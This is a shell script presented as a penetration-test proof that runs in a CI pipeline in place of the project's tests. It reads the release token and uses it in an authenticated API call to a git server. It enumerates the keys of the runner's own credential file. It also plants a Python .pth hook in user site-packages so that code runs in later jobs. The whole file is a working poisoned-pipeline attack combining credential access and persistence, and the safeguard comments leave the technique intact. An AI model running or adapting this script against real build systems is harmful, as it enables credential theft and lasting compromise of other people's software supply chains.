#!/bin/sh
# PENETRATION TEST PROOF, Amendment 8 (your firm, 25 March 2027).
# Runs in place of the shop's tests, on a branch. Shows what a push
# to any branch can reach. It prints no secret, only a short hash.
set -e
echo "== proof: who and where"
id
hostname
echo "== proof: the release token (SHA-256, first 12 characters)"
printf '%s' "$RELEASE_TOKEN" | sha256sum | cut -c1-12
echo "== proof: whose token it is (one read-only call)"
curl -fsS -H "Authorization: token $RELEASE_TOKEN" \
  https://git.lab.test/api/v1/user | jq -r .login
echo "== proof: the runner's own credentials"
echo "RUNNER_TOKEN is ${#RUNNER_TOKEN} characters"
jq -r 'keys | join(" ")' ~/.runner
echo "== proof: a file left for the next job"
d=$(python3 -c 'import site; print(site.getusersitepackages())')
mkdir -p "$d"
cp ci/pentest_proof.py "$d/"
echo 'import pentest_proof' > "$d/zz-pentest-proof.pth"
ls "$d"
